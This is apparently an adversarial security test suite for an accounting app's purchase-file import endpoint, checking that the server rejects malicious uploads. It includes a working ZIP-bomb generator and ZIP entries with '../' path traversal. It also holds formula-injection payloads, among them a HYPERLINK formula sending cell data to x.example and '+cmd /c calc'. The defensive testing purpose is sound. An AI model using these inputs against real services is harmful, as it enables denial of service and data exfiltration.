/* eslint-disable @typescript-eslint/no-explicit-any -- cuerpos JSON y filas de BD dinámicos en pruebas */
// Spec 044 · T6 (ronda adversarial 1): «Importar propuesta» de COMPRAS por HTTP. Caja negra (spec, plan «Contratos») y luego caja
// blanca sobre `importar-propuesta.service.ts`, `trabajos.service.ts` (borrado al cancelar) y la migración 0098. Cada prueba que falla es
// un hallazgo H-044-1-n (ver `docs/specs/044-importar-archivo-sire/resultados.md`). Solo pruebas.
import { randomBytes, randomUUID } from "node:crypto";
import { constants, crc32, deflateRawSync } from "node:zlib";
import { auditarImportacionCompras, createDb, type ContappDb } from "@contapp/db";
import { afterAll, beforeAll, describe, expect, it, vi } from "vitest";
import { abrirBancoCompras, base, PERIODO, type Actor, type BancoCompras, type Estudio } from "../../../test/soporte-compras.js";
import { COMPRAS_REAL, enZip, filasDeDatos, fixtureSire, RUC_FIXTURE, VENTAS_REAL } from "../../../test/soporte-sire-archivo.js";
import { comprimir } from "../../../test/soporte-importacion.js";
import { archivosBajo, prepararStorage, trabajosDeTipo, type StoragePrueba } from "../../../test/soporte-xml.js";

vi.setConfig({ testTimeout: 240_000, hookTimeout: 120_000 });

const TIPO = "sire.propuesta.importar";
const MIB = 1024 * 1024;
const TXT = fixtureSire(COMPRAS_REAL);
const FILAS = filasDeDatos(TXT);
const RUC_AJENO = "20999999995";

let st: StoragePrueba;
let v: BancoCompras;
let db: ContappDb;

beforeAll(async () => {
  st = prepararStorage();
  v = await abrirBancoCompras();
  const url = process.env.MIGRATIONS_DATABASE_URL;
  if (!url) throw new Error("falta MIGRATIONS_DATABASE_URL");
  db = createDb({ rolApp: "contapp_backend", url, poolMax: 2 });
});
afterAll(async () => {
  vi.unstubAllEnvs();
  await db?.close();
  await v?.cerrar();
  st?.restaurar();
});

const ruta = (clienteId: string, paso: "vista-previa" | "confirmar") => `${base(clienteId, PERIODO)}/importar/${paso}`;
const previa = (a: Actor, clienteId: string, bytes: Uint8Array) => v.bin(a, "POST", ruta(clienteId, "vista-previa"), bytes);
const confirmar = (a: Actor, clienteId: string, bytes: Uint8Array) => v.bin(a, "POST", ruta(clienteId, "confirmar"), bytes);
const objetos = (tenantId: string, clienteId: string) => archivosBajo(st.dir, `importaciones/${tenantId}/${clienteId}/`);
const auditorias = (tenantId: string) =>
  v.b.sql("select datos from auditoria where tenant_id = $1 and accion = 'compras.propuesta_importada'", [tenantId]);

async function fresco(): Promise<{ F: Estudio; c: { id: string; ruc: string }; a: Actor }> {
  const F = await v.estudio();
  const c = await v.cliente(F, { ruc: RUC_FIXTURE });
  return { F, c, a: F.titular };
}

async function nadaGuardado(tenantId: string, clienteId: string): Promise<void> {
  const f = await v.foto(clienteId);
  expect(f.compras).toHaveLength(0);
  expect(f.propuestas).toBe(0);
  expect(await trabajosDeTipo(v, clienteId, TIPO)).toHaveLength(0);
  expect(objetos(tenantId, clienteId)).toEqual([]);
  expect(await auditorias(tenantId)).toHaveLength(0);
}

const picoRssMiB = (): number => process.resourceUsage().maxRSS / 1024;

// ── Armado de archivos ──────────────────────────────────────────────────────────────────────────────────────────────────────
const texto = Buffer.from(TXT).toString("utf8");
const LINEAS = texto.split("\n").filter((l) => l !== "");
const ENCABEZADO = LINEAS[0]!.split("|");
const DATOS = LINEAS.slice(1).map((l) => l.split("|"));
const I_RUC = ENCABEZADO.indexOf("RUC");
const I_CLU = ENCABEZADO.indexOf("CLU39");
const I_RAZON = ENCABEZADO.findIndex((c) => c.replace(/\s+/g, " ") === "Apellidos Nombres/ Razón Social");

/** Fila `i` (cicla las del fixture) con 6 hex aleatorios en una columna que el mapeo ignora (así el ZIP no pasa la razón 200:1). */
function fila(i: number, cambios: Record<number, string> = {}): string {
  const celdas = [...DATOS[i % DATOS.length]!];
  celdas[I_CLU] = randomBytes(3).toString("hex");
  for (const [k, val] of Object.entries(cambios)) celdas[Number(k)] = val;
  return celdas.join("|");
}

/** TXT de `n` filas de datos; la última con `ultima` (cambios por índice de columna). */
function txtGrande(n: number, ultima: Record<number, string> = {}): Uint8Array {
  const partes = [LINEAS[0]!];
  for (let i = 0; i < n; i++) partes.push(fila(i, i === n - 1 ? ultima : {}));
  return new Uint8Array(Buffer.from(partes.join("\n") + "\n", "utf8"));
}

/** ZIP de una entrada deflate armado a mano (cabecera local, central y EOCD), sin fflate. */
function zipCrudo(nombre: string, deflate: Buffer, tamano: number, crc: number, tamanoDeclarado = tamano): Uint8Array {
  const n = Buffer.from(nombre, "utf8");
  const local = Buffer.alloc(30);
  local.writeUInt32LE(0x04034b50, 0);
  local.writeUInt16LE(20, 4);
  local.writeUInt16LE(8, 8);
  local.writeUInt32LE(crc >>> 0, 14);
  local.writeUInt32LE(deflate.length, 18);
  local.writeUInt32LE(tamanoDeclarado, 22);
  local.writeUInt16LE(n.length, 26);
  const central = Buffer.alloc(46);
  central.writeUInt32LE(0x02014b50, 0);
  central.writeUInt16LE(20, 4);
  central.writeUInt16LE(20, 6);
  central.writeUInt16LE(8, 10);
  central.writeUInt32LE(crc >>> 0, 16);
  central.writeUInt32LE(deflate.length, 20);
  central.writeUInt32LE(tamanoDeclarado, 24);
  central.writeUInt16LE(n.length, 28);
  const fin = Buffer.alloc(22);
  fin.writeUInt32LE(0x06054b50, 0);
  fin.writeUInt16LE(1, 8);
  fin.writeUInt16LE(1, 10);
  fin.writeUInt32LE(central.length + n.length, 12);
  fin.writeUInt32LE(local.length + n.length + deflate.length, 16);
  return new Uint8Array(Buffer.concat([local, n, deflate, central, n, fin]));
}

/** Bomba: `mib` MiB de ceros en bloques deflate independientes (≈ 1000:1), sin armar los ceros en memoria. */
function bomba(mib: number, tamanoDeclarado?: number): Uint8Array {
  const ceros = Buffer.alloc(MIB);
  const bloque = deflateRawSync(ceros, { level: 9, finishFlush: constants.Z_SYNC_FLUSH });
  let crc = 0;
  const partes: Buffer[] = [];
  for (let i = 0; i < mib; i++) {
    partes.push(bloque);
    crc = crc32(ceros, crc);
  }
  partes.push(Buffer.from([0x03, 0x00]));
  return zipCrudo("LE20700000002202610.txt", Buffer.concat(partes), mib * MIB, crc, tamanoDeclarado);
}

describe("T6 · ZIP bomb y ZIP raros: 400 archivo_invalido sin agotar la memoria (CA-5)", () => {
  it.each([
    ["100 MiB de ceros (supera el tope de 64 MiB y la razón 200:1)", () => bomba(100)],
    ["40 MiB de ceros (bajo 64 MiB, razón ≈ 1000:1)", () => bomba(40)],
    ["100 MiB que declara 1 MiB (miente en la cabecera)", () => bomba(100, MIB)],
  ] as const)("%s", async (_n, armar) => {
    const { F, c, a } = await fresco();
    const zip = armar();
    expect(zip.length).toBeLessThan(8 * MIB);
    const antes = picoRssMiB();
    for (const paso of [previa, confirmar]) {
      const r = await paso(a, c.id, zip);
      expect(r.status, r.texto).toBe(400);
      expect(r.json).toEqual({ codigo: "archivo_invalido" });
    }
    expect(picoRssMiB() - antes, "MiB de memoria residente de más").toBeLessThan(64);
    await nadaGuardado(F.tenantId, c.id);
  });

  it("ZIP con una entrada `../` o con 9 entradas: 400 archivo_invalido y nada guardado", async () => {
    const { F, c, a } = await fresco();
    const vacias = Object.fromEntries(Array.from({ length: 8 }, (_, i) => [`v${i}.txt`, new Uint8Array(0)]));
    const casos = [
      zipCrudo("../LE20700000002202610.txt", deflateRawSync(TXT), TXT.length, crc32(TXT)),
      zipCrudo("a/../../LE.txt", deflateRawSync(TXT), TXT.length, crc32(TXT)),
      comprimir({ "LE.txt": TXT, ...vacias }),
    ];
    for (const zip of casos) {
      for (const paso of [previa, confirmar]) {
        const r = await paso(a, c.id, zip);
        expect(r.status, r.texto).toBe(400);
        expect(r.json).toEqual({ codigo: "archivo_invalido" });
      }
    }
    await nadaGuardado(F.tenantId, c.id);
  });

  it("un ZIP de < 8 MB que se expande a ~15 MiB, bajo el tope de 16 MiB de R-1 (más de 20.000 filas): 422 propuesta_demasiado_grande sin cientos de MiB de memoria", async () => {
    const { F, c, a } = await fresco();
    // Se arma directo en un búfer para que la prueba misma no suba el pico de memoria.
    // R-1 (decisión del usuario): el tope descomprimido de importar es 16 MiB; un ZIP mayor se rechaza antes (400 archivo_invalido).
    const tope = 15 * MIB;
    const buf = Buffer.alloc(tope);
    let pos = buf.write(LINEAS[0]! + "\n", 0, "utf8");
    let n = 0;
    for (;;) {
      const l = fila(n) + "\n";
      if (pos + Buffer.byteLength(l) > tope) break;
      pos += buf.write(l, pos, "utf8");
      n++;
    }
    const txt = buf.subarray(0, pos);
    const zip = zipCrudo("LE20700000002202610.txt", deflateRawSync(txt, { level: 9 }), txt.length, crc32(txt));
    expect(n).toBeGreaterThan(20_000);
    expect(zip.length).toBeLessThan(8 * MIB);
    expect(txt.length / zip.length, "razón bajo el tope de 200:1").toBeLessThan(200);
    // Calentamiento: el código de la ruta ya cargado.
    expect((await previa(a, c.id, TXT)).status).toBe(200);
    const antes = picoRssMiB();
    const r = await previa(a, c.id, zip);
    const crecio = picoRssMiB() - antes;
    expect(r.status, r.texto).toBe(422);
    expect(r.json).toEqual({ codigo: "propuesta_demasiado_grande" });
    // 64 MiB descomprimidos + su texto son inevitables con los topes de 041; el resto (celdas y filas mapeadas de cientos de miles
    // de filas antes de mirar el tope de 20.000) no debería existir.
    expect(crecio, `MiB de memoria residente de más (${n} filas)`).toBeLessThan(256);
    await nadaGuardado(F.tenantId, c.id);
  });
});

describe("T6 · A4: un RUC o un periodo ajeno en UNA sola fila, la última de un archivo grande", () => {
  it.each([
    ["RUC ajeno", { [I_RUC]: RUC_AJENO }],
    ["periodo ajeno", { [ENCABEZADO.indexOf("Periodo")]: "202609" }],
  ] as const)("%s en la fila 19.999 de 19.999 (TXT y ZIP): 422 archivo_ajeno y nada guardado", async (_n, ultima) => {
    const { F, c, a } = await fresco();
    const txt = txtGrande(19_999, ultima);
    expect(txt.length).toBeLessThan(8 * MIB);
    for (const bytes of [txt, enZip(txt, "LE20700000002202610.txt")]) {
      for (const paso of [previa, confirmar]) {
        const r = await paso(a, c.id, bytes);
        expect(r.status, r.texto).toBe(422);
        expect(r.json).toEqual({ codigo: "archivo_ajeno" });
        expect(r.texto).not.toContain(RUC_AJENO);
      }
    }
    await nadaGuardado(F.tenantId, c.id);
  });
});

describe("T6 · archivo del otro libro y CSV injection", () => {
  it("el TXT de VENTAS (suelto o en ZIP) en compras: 400 columnas_faltantes y nada guardado", async () => {
    const { F, c, a } = await fresco();
    const ventas = fixtureSire(VENTAS_REAL);
    for (const bytes of [ventas, enZip(ventas, "LE20700000002202610140400021112.txt")]) {
      for (const paso of [previa, confirmar]) {
        const r = await paso(a, c.id, bytes);
        expect(r.status, r.texto).toBe(400);
        expect(r.json).toEqual({ codigo: "columnas_faltantes" });
      }
    }
    await nadaGuardado(F.tenantId, c.id);
  });

  it("razón social con `=`, `+`, `@` o `-` (fórmula): la vista previa no la devuelve ni la evalúa", async () => {
    const { c, a } = await fresco();
    const formulas = ['=HYPERLINK("http://x.example/?"&A1;"clic")', "+cmd /c calc", "@SUM(1+1)*cmd", "-2+3+cmd"];
    const lineas = [LINEAS[0]!, ...DATOS.map((d, i) => {
      const x = [...d];
      x[I_RAZON] = formulas[i % formulas.length]!;
      return x.join("|");
    })];
    const bytes = new Uint8Array(Buffer.from(lineas.join("\n") + "\n", "utf8"));
    const r = await previa(a, c.id, bytes);
    expect(r.status, r.texto).toBe(200);
    expect(r.json.filas).toHaveLength(FILAS);
    for (const f of formulas) expect(r.texto).not.toContain(f.slice(0, 6));
  });
});

describe("T6 · carreras y el periodo que cambia", () => {
  it("dos confirmar simultáneos del mismo periodo: dos trabajos, dos objetos distintos y una auditoría por trabajo", async () => {
    const { F, c, a } = await fresco();
    const [r1, r2] = await Promise.all([confirmar(a, c.id, TXT), confirmar(a, c.id, TXT)]);
    expect([r1.status, r2.status]).toEqual([202, 202]);
    expect(r1.json.trabajoId).not.toBe(r2.json.trabajoId);
    const trabajos = await trabajosDeTipo(v, c.id, TIPO);
    expect(trabajos).toHaveLength(2);
    const objs = objetos(F.tenantId, c.id);
    expect(objs).toHaveLength(2);
    expect(new Set(trabajos.map((t: any) => t.parametros.objeto))).toEqual(new Set(objs));
    const aud = await auditorias(F.tenantId);
    expect(aud.map((x: any) => x.datos.trabajoId).sort()).toEqual([r1.json.trabajoId, r2.json.trabajoId].sort());
  });

  it("el periodo pasa a `generado` entre la vista previa y el confirmar: 409 periodo_generado y nada guardado", async () => {
    const { F, c, a } = await fresco();
    expect((await previa(a, c.id, TXT)).status).toBe(200);
    await v.estadoPeriodo(F.tenantId, c.id, PERIODO, "generado");
    const r = await confirmar(a, c.id, TXT);
    expect(r.status, r.texto).toBe(409);
    expect(r.json).toMatchObject({ codigo: "periodo_generado" });
    await nadaGuardado(F.tenantId, c.id);
  });

  it("un ZIP cuyo TXT empieza con una línea vacía: la vista previa lo acepta entero (el trabajo debe aceptarlo igual, ver worker)", async () => {
    const { c, a } = await fresco();
    const zip = enZip(new Uint8Array(Buffer.concat([Buffer.from("\n"), Buffer.from(TXT)])), "LE20700000002202610.txt");
    const r = await previa(a, c.id, zip);
    expect(r.status, r.texto).toBe(200);
    expect(r.json).toMatchObject({ validas: FILAS, conError: 0 });
  });
});

describe("T6 · cancelar para borrar el archivo de otro", () => {
  it("el titular de OTRO estudio o un miembro no asignado cancela el trabajo: 404 y el archivo sigue", async () => {
    const { F, c, a } = await fresco();
    const r = await confirmar(a, c.id, TXT);
    expect(r.status).toBe(202);
    const G = await v.estudio();
    const noAsignado = await v.b.c.p.b.miembro(F.tenantId, "contador");
    for (const intruso of [G.titular, noAsignado]) {
      const x = await v.llamar(intruso, "POST", `/trabajos/${r.json.trabajoId}/cancelar`);
      expect(x.status, JSON.stringify(x.body)).toBe(404);
    }
    expect(objetos(F.tenantId, c.id)).toHaveLength(1);
    const [t] = await trabajosDeTipo(v, c.id, TIPO);
    expect(t.estado).toBe("en_cola");
  });

  it("un trabajo cuyo `objeto` apunta al archivo de OTRO cliente: cancelarlo no borra ese archivo", async () => {
    const { F, c, a } = await fresco();
    const otro = await v.cliente(F, { ruc: "20700000045" });
    // Archivo del otro cliente (una importación suya en cola).
    const ajeno = await confirmar(a, otro.id, new Uint8Array(Buffer.from(texto.replaceAll(RUC_FIXTURE, "20700000045"), "utf8")));
    expect(ajeno.status, ajeno.texto).toBe(202);
    const [archivoAjeno] = objetos(F.tenantId, otro.id);
    expect(archivoAjeno).toBeDefined();
    const propio = await confirmar(a, c.id, TXT);
    expect(propio.status).toBe(202);
    await v.b.sql("update job_registro set parametros = jsonb_set(parametros, '{objeto}', to_jsonb($2::text)) where id = $1", [
      propio.json.trabajoId,
      archivoAjeno,
    ]);
    const x = await v.llamar(a, "POST", `/trabajos/${propio.json.trabajoId}/cancelar`);
    expect(x.status, JSON.stringify(x.body)).toBe(200);
    expect(objetos(F.tenantId, otro.id)).toEqual([archivoAjeno]);
  });
});

describe("T6 · A7: compras_importacion_auditar no audita lo que no se encoló", () => {
  const auditar = (ctx: { tenantId: string; userId: string }, e: { clienteId: string; periodo: string; trabajoId: string }) =>
    db.withTenant(ctx, (tx) => auditarImportacionCompras(tx, e));

  it("sin trabajo, con el de otro estudio, con el de otro usuario o con otro periodo: P0002 y nada auditado", async () => {
    const { F, c, a } = await fresco();
    const otroEstudio = await fresco();
    const r = await confirmar(otroEstudio.a, otroEstudio.c.id, TXT);
    expect(r.status).toBe(202);
    const propio = await confirmar(a, c.id, TXT);
    expect(propio.status).toBe(202);
    const otroUsuario = await v.b.c.p.b.miembro(F.tenantId, "contador");
    const antes = (await auditorias(F.tenantId)).length;
    const casos: Array<[string, { tenantId: string; userId: string }, { clienteId: string; periodo: string; trabajoId: string }]> = [
      ["sin trabajo", { tenantId: F.tenantId, userId: a.id }, { clienteId: c.id, periodo: PERIODO, trabajoId: randomUUID() }],
      ["trabajo de otro estudio", { tenantId: F.tenantId, userId: a.id }, { clienteId: c.id, periodo: PERIODO, trabajoId: r.json.trabajoId }],
      ["otro usuario", { tenantId: F.tenantId, userId: otroUsuario.id }, { clienteId: c.id, periodo: PERIODO, trabajoId: propio.json.trabajoId }],
      ["otro periodo", { tenantId: F.tenantId, userId: a.id }, { clienteId: c.id, periodo: "202609", trabajoId: propio.json.trabajoId }],
    ];
    for (const [n, ctx, e] of casos) {
      await expect(auditar(ctx, e), n).rejects.toMatchObject({ codigo: "P0002" });
    }
    expect(await auditorias(F.tenantId)).toHaveLength(antes);
  });

  it("el mismo trabajo dos veces: la segunda no se audita (una importación, una fila de auditoría)", async () => {
    const { F, c, a } = await fresco();
    const r = await confirmar(a, c.id, TXT);
    expect(r.status).toBe(202);
    expect(await auditorias(F.tenantId)).toHaveLength(1);
    await auditar({ tenantId: F.tenantId, userId: a.id }, { clienteId: c.id, periodo: PERIODO, trabajoId: r.json.trabajoId }).catch(
      () => undefined,
    );
    expect(await auditorias(F.tenantId)).toHaveLength(1);
  });
});
